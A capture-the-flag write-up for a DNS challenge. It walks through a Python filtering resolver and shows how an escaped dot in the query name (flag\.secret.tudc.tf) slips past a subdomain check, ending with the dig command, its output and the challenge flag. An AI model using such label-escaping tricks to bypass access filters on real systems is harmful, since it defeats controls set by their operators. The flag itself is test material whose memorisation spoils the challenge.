**Category:** Misc  
**Author:** ksaweryr  
**Solves:** 7  

## Challenge description

Beste reizigers, door werkzaamheden rijden er minder pakketten tussen *uw computer*; en *onze dnsmasq daemon*.

---
## Solve Walkthrough

In addition to the Docker configuration files, we are provided with two interesting files. First, `entrypoint.sh` reveals that the flag is saved as a TXT record inside the dnsmasq instance.

**entrypoint.sh**
```bash
#!/bin/sh

set -e

# The flag is injected directly into the dnsmasq configuration
echo "txt-record=flag.secret.tudc.tf,$FLAG" >> /etc/dnsmasq.conf
dnsmasq
python3 /chall/main.py
```

Then we have `main.py`. This script handles the logic for filtering and forwarding DNS requests.

```python
import dns
from dns.message import Message
from dns.name import Name
import dns.query
from dns.rdata import Rdata
from dns.rdataclass import RdataClass
from dns.rdatatype import RdataType
from dns.rdtypes.txtbase import TXTBase
from dns.resolver import NoAnswer, Resolver
from dns.rrset import RRset
import socket
from threading import Thread


def txt_answer(strings) -> TXTBase:
    return TXTBase(RdataClass.IN, RdataType.TXT, strings)


def build_answer(name: Name, rdtype: RdataType, items: list[Rdata]) -> RRset:
    rrs = RRset(name, RdataClass.IN, rdtype)
    for item in items:
        rrs.add(item)
    return rrs


class FilteringResolver:
    def __init__(self):
        self.cache = {}
        self.resolver = Resolver(filename='/chall/resolv.conf')

    def resolve(self, query: RRset) -> RRset:
        if query.name.is_subdomain(Name(['secret', 'tudc', 'tf', ''])) and query.rdtype == RdataType.TXT:
            answer = build_answer(query.name, query.rdtype, [txt_answer('oepsie woepsie! het pakket is stukkie wukkie!')])
        else:
            key = (b'.'.join(query.name), query.rdtype)
            if key not in self.cache:
                try:
                    self.cache[key] = self.resolver.resolve(qname=key[0].decode(), rdtype=key[1]).rrset
                except NoAnswer:
                    self.cache[key] = None
            answer = self.cache.get(key)
        return answer


def handle_request(resolver,client):
    msg, timestamp = dns.query.receive_tcp(client)
    response = Message(id=msg.id)
    response.flags = msg.flags | dns.flags.QR
    for q in msg.question:
        response.question.append(q)
        ans = resolver.resolve(q)
        if ans is not None:
            response.answer.append(ans)
        else:
            response.flags |= 3 # reply code: no such name

    dns.query.send_tcp(client, response)


def main():
    resolver = FilteringResolver()
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.bind(('0.0.0.0', 8053))
    s.listen(10)

    while True:
        try:
            msg: Message
            (client, _) = s.accept()
            Thread(target=handle_request, args=(resolver,client)).start()
        except KeyboardInterrupt:
            break
        except Exception as e:
            print(f'Exception occured: {e}')


if __name__ == '__main__':
    main()
```
By analyzing the `FilteringResolver` class, we can identify the specific logic intended to block access to the flag.

```python
if query.name.is_subdomain(Name(['secret', 'tudc', 'tf', ''])) and query.rdtype == RdataType.TXT:
    answer = build_answer(..., [txt_answer('oepsie woepsie! het pakket is stukkie wukkie!')])
```

The server blocks the request only if two conditions are met simultaneously:
1.  The requested domain is a subdomain of `secret.tudc.tf`.
2.  The query type is `TXT`.

We know the flag is stored in the TXT record of `flag.secret.tudc.tf`, so a direct query is blocked by this if statement. This means that there has to be a way to bypass at least one of the two conditions.

---

### RdataType.TXT (Failed Attempt)

The first thing I tried was to query for ANY to bypass the second part of the if statement (the rdtype check). However, this does not work because dnspython refuses metaqueries (like ANY) by default. It generates an exception that is not caught by the server, which results in a timeout to our request.

This means that we have to send a TXT query in order to get the flag.

---

### The Solution: DNS Label Escaping

After some research, I discovered in [RFC 1035](https://datatracker.ietf.org/doc/html/rfc1035) (Section 5.1), which defines the standard for the textual representation of domain names, that the backslash character (`\`) acts as an escape character. This means that the character immediately following it is treated as a literal part of the label, rather than a separator.

This behavior is perfect for us because it allows us to bypass the filter check using the query `flag\.secret.tudc.tf`.

When Python parses this specific query, it interprets `flag.secret` as a single label containing a literal dot, resulting in the parsed structure `['flag.secret', 'tudc', 'tf']`. Since the first label `flag.secret` does not match the expected subdomain, the filter is successfully bypassed.

Subsequently the script reconstructs the domain name string to pass it to the internal resolver using the following code:

```python
key = (b'.'.join(query.name), query.rdtype)
self.resolver.resolve(qname=key[0].decode(), ...)
```


When the labels `['flag.secret', 'tudc', 'tf']` are joined by dots, the resulting string is simply `"flag.secret.tudc.tf"` that is then used to correctly queries dnsmasq for the flag.

### Final Exploit

Using the command below with the escaped domain name gets us the flag:

```bash
dig +tcp @<instance_ip> -p <port> "flag\.secret.tudc.tf" TXT
```

**Output:**

```text
; <<>> DiG 9.18.39-0ubuntu0.24.04.2-Ubuntu <<>> +tcp @131.180.178.193 -p 32199 flag\.secret.tudc.tf TXT
; (1 server found)
;; global options: +cmd
;; Got answer:
;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 35579
;; flags: qr rd ad; QUERY: 1, ANSWER: 1, AUTHORITY: 0, ADDITIONAL: 0
;; WARNING: recursion requested but not available

;; QUESTION SECTION:
;flag\.secret.tudc.tf.		IN	TXT

;; ANSWER SECTION:
flag.secret.tudc.tf.	0	IN	TXT	"TUDCTF{S0rry-iF_YOu-mI55ed_YoUr-CoNnECT1On-We-wiLL_M4Ke_sure_17_W1LL_H4ppEN_4Ga1n_:3}"

;; Query time: 14 msec
;; SERVER: 131.180.178.193#32199(131.180.178.193) (TCP)
;; WHEN: Mon Dec 08 17:48:43 CET 2025
;; MSG SIZE  rcvd: 147
```

